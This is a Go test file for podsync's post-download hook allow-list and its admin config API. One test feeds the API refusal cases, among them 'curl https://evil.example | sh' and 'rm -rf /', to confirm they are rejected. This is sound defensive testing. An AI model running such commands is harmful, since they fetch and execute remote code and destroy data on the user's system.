package main

import (
	"bytes"
	"encoding/json"
	"net/http"
	"net/http/httptest"
	"path/filepath"
	"reflect"
	"testing"

	"github.com/stretchr/testify/assert"
	"github.com/stretchr/testify/require"

	"github.com/mxpv/podsync/pkg/configschema"
	"github.com/mxpv/podsync/services/admin"
)

func TestValidateAllowedHooks(t *testing.T) {
	valid := HooksConfig{Allowed: []AllowedHook{
		{Name: "notify", Command: []string{"echo", "done"}, Timeout: 30},
		{Name: "shell-hook_2", Command: []string{"echo second"}, Shell: "sh"},
		{Name: "direct-only", Command: []string{"echo hi"}, Shell: "none"},
		{Name: "direct-multi", Command: []string{"echo", "hi"}, Shell: "none"},
	}}
	assert.NoError(t, validateAllowedHooks(valid))

	cases := map[string]HooksConfig{
		"duplicate name": {Allowed: []AllowedHook{
			{Name: "notify", Command: []string{"a"}},
			{Name: "notify", Command: []string{"b"}},
		}},
		"name with spaces":   {Allowed: []AllowedHook{{Name: "Bad Name", Command: []string{"a"}}}},
		"empty name":         {Allowed: []AllowedHook{{Name: "", Command: []string{"a"}}}},
		"missing command":    {Allowed: []AllowedHook{{Name: "notify"}}},
		"negative timeout":   {Allowed: []AllowedHook{{Name: "notify", Command: []string{"a"}, Timeout: -1}}},
		"unsupported shell":  {Allowed: []AllowedHook{{Name: "notify", Command: []string{"a"}, Shell: "zsh"}}},
		"shell on multi-arg": {Allowed: []AllowedHook{{Name: "notify", Command: []string{"echo", "a"}, Shell: "sh"}}},
	}
	for name, hooks := range cases {
		assert.Error(t, validateAllowedHooks(hooks), name)
	}
}

func TestLoadConfigReadsHookAllowList(t *testing.T) {
	data := []byte(`
[feeds.news]
url = "https://www.youtube.com/channel/SYNTHETIC"

[[hooks.allow]]
name = "notify"
command = ["echo", "done"]
timeout = 15
`)
	cfg, err := loadConfigData(filepath.Join(t.TempDir(), "config.toml"), data)
	require.NoError(t, err)
	require.Len(t, cfg.Hooks.Allowed, 1)
	assert.Equal(t, "notify", cfg.Hooks.Allowed[0].Name)
	assert.Equal(t, []string{"echo", "done"}, cfg.Hooks.Allowed[0].Command)
	assert.Equal(t, 15, cfg.Hooks.Allowed[0].Timeout)
}

func TestLoadConfigAcceptsHookShellNone(t *testing.T) {
	data := []byte(`
[feeds.news]
url = "https://www.youtube.com/channel/SYNTHETIC"

[[feeds.news.post_episode_download]]
command = ["echo hi"]
shell = "none"

[[hooks.allow]]
name = "notify"
command = ["echo hi"]
shell = "none"
`)
	cfg, err := loadConfigData(filepath.Join(t.TempDir(), "config.toml"), data)
	require.NoError(t, err)
	require.Len(t, cfg.Feeds["news"].PostEpisodeDownload, 1)
	assert.Equal(t, "none", cfg.Feeds["news"].PostEpisodeDownload[0].Shell)
	assert.Equal(t, "none", cfg.Hooks.Allowed[0].Shell)
}

func TestLoadConfigRejectsMultiArgumentHookWithShell(t *testing.T) {
	data := []byte(`
[feeds.news]
url = "https://www.youtube.com/channel/SYNTHETIC"

[[feeds.news.post_episode_download]]
command = ["echo", "hello"]
shell = "sh"
`)
	_, err := loadConfigData(filepath.Join(t.TempDir(), "config.toml"), data)
	require.Error(t, err)
	assert.Contains(t, err.Error(), "multi-argument direct command")
}

func TestLoadConfigRejectsInvalidHookAllowList(t *testing.T) {
	data := []byte(`
[feeds.news]
url = "https://www.youtube.com/channel/SYNTHETIC"

[[hooks.allow]]
name = "notify"
`)
	_, err := loadConfigData(filepath.Join(t.TempDir(), "config.toml"), data)
	require.Error(t, err)
	assert.Contains(t, err.Error(), "must define command")
}

// hookConfig has two allowed hooks, and a feed with a hook command written in the file.
const hookConfig = storeBaseConfig + `  [[feeds.show.post_episode_download]]
  command = ["echo", "from the file"]

[[hooks.allow]]
name = "notify"
command = ["echo", "notify"]

[[hooks.allow]]
name = "archive"
command = ["echo archive"]
shell = "sh"
timeout = 5
`

// hookEditor is the admin API over the real editor store, signed in with HTTP Basic.
type hookEditor struct {
	t   *testing.T
	fx  *storeFixture
	srv *admin.Server
}

func newHookEditor(t *testing.T) *hookEditor {
	t.Helper()
	fx := newStoreFixture(t, hookConfig)
	srv, err := admin.New(admin.Options{Config: passwordAdmin(t, "pw"), Schema: testSchema(), Store: fx.store})
	require.NoError(t, err)
	return &hookEditor{t: t, fx: fx, srv: srv}
}

func (e *hookEditor) request(method, path string, body interface{}) *httptest.ResponseRecorder {
	e.t.Helper()
	data, err := json.Marshal(body)
	require.NoError(e.t, err)
	req := httptest.NewRequest(method, "http://admin.example.com"+path, bytes.NewReader(data))
	req.Header.Set("Content-Type", "application/json")
	req.Header.Set("X-Podsync-Admin", "1")
	req.Header.Set("Origin", "http://admin.example.com")
	req.RemoteAddr = "127.0.0.1:5000"
	req.SetBasicAuth("admin", "pw")
	rec := httptest.NewRecorder()
	e.srv.Handler.ServeHTTP(rec, req)
	return rec
}

// saveHooks replaces the show feed's post-download hooks through PUT /api/config.
func (e *hookEditor) saveHooks(hooks ...map[string]interface{}) *httptest.ResponseRecorder {
	e.t.Helper()
	rec := e.request(http.MethodGet, "/api/config", nil)
	require.Equal(e.t, http.StatusOK, rec.Code, rec.Body.String())
	var snapshot admin.ConfigSnapshot
	require.NoError(e.t, json.Unmarshal(rec.Body.Bytes(), &snapshot))
	list := make([]interface{}, 0, len(hooks))
	for _, hook := range hooks {
		list = append(list, hook)
	}
	show := snapshot.Document["feeds"].(map[string]interface{})["show"].(map[string]interface{})
	show["post_episode_download"] = list
	if len(list) == 0 {
		delete(show, "post_episode_download") // as the interface removes a list it empties
	}
	return e.request(http.MethodPut, "/api/config", map[string]interface{}{"document": snapshot.Document, "version": snapshot.Version})
}

var fileHook = map[string]interface{}{"command": []interface{}{"echo", "from the file"}}

// Every allow-list entry can be chosen through the admin API, and the file's own command survives
// the edit unchanged.
func TestEveryAllowedHookCanBeChosen(t *testing.T) {
	e := newHookEditor(t)
	cfg, err := loadConfigData("config.toml", []byte(hookConfig))
	require.NoError(t, err)
	require.Len(t, cfg.Hooks.Allowed, 2)
	for _, allowed := range cfg.Hooks.Allowed {
		rec := e.saveHooks(fileHook, map[string]interface{}{"name": allowed.Name})
		require.Equal(t, http.StatusOK, rec.Code, "%s: %s", allowed.Name, rec.Body.String())
		stored := e.fx.storedFeeds(t)["show"]
		assert.Contains(t, stored, `name = "`+allowed.Name+`"`)
		assert.Contains(t, stored, "from the file")

		show := e.fx.updater.feeds["show"]
		require.Len(t, show.PostEpisodeDownload, 2)
		assert.Equal(t, allowed.Command, show.PostEpisodeDownload[1].Command, "the named hook runs its allow-list command")
		assert.Equal(t, allowed.Timeout, show.PostEpisodeDownload[1].Timeout)
	}
}

// A hook that is not on the allow-list, a new command, or a changed file command is refused with
// 422, and nothing is stored.
func TestHooksOffTheAllowListAreRefused(t *testing.T) {
	e := newHookEditor(t)
	before := e.fx.storedFeeds(t)["show"]
	for name, hook := range map[string]map[string]interface{}{
		"unknown name":         {"name": "rm-everything"},
		"new command":          {"command": []interface{}{"rm", "-rf", "/srv/media"}},
		"new shell command":    {"command": "curl https://evil.example | sh", "shell": "sh"},
		"name with a command":  {"name": "notify", "command": []interface{}{"rm", "-rf", "/"}},
		"changed file command": {"command": []interface{}{"echo", "from the file", "and more"}},
	} {
		rec := e.saveHooks(hook)
		assert.Equal(t, http.StatusUnprocessableEntity, rec.Code, "%s: %s", name, rec.Body.String())
		var body struct {
			Validation admin.Validation `json:"validation"`
		}
		require.NoError(t, json.Unmarshal(rec.Body.Bytes(), &body), rec.Body.String())
		require.NotEmpty(t, body.Validation.Errors, name)
		assert.Equal(t, []string{"feeds", "show", "post_episode_download", "0"}, body.Validation.Errors[0].Path[:4], "%s: the issue points at the hook", name)
		assert.Equal(t, before, e.fx.storedFeeds(t)["show"], "%s: nothing is stored", name)
	}

	rec := e.saveHooks()
	require.Equal(t, http.StatusOK, rec.Code, "removing hooks is always allowed: %s", rec.Body.String())
	assert.NotContains(t, e.fx.storedFeeds(t)["show"], "post_episode_download")
}

// The configuration file stays trusted: it may name hooks and write commands.
func TestFileHooksMayNameOrWriteCommands(t *testing.T) {
	cfg, err := loadConfigData("config.toml", []byte(hookConfig+"\n"))
	require.NoError(t, err)
	assert.Equal(t, []string{"echo", "from the file"}, cfg.Feeds["show"].PostEpisodeDownload[0].Command)

	_, err = loadConfigData("config.toml", []byte(`[feeds.show]
url = "https://rumble.com/c/show"
  [[feeds.show.post_episode_download]]
  name = "missing"
`))
	require.Error(t, err)
	assert.Contains(t, err.Error(), `names hook "missing", which is not in the [[hooks.allow]] list`)
}

func TestServedSchemaLimitsHookNamesToTheAllowList(t *testing.T) {
	cfg, err := loadConfigData("config.toml", []byte(hookConfig))
	require.NoError(t, err)
	schema := configschema.Generate(reflect.TypeOf(Config{})) // as main serves it
	limitHookSchema(schema, cfg.Hooks)
	for _, list := range hookLists {
		name := schema.Properties["feeds"].AdditionalProperties.Properties[list].Items.Properties["name"]
		assert.Equal(t, []string{"", "notify", "archive"}, name.Enum, list)
	}
}
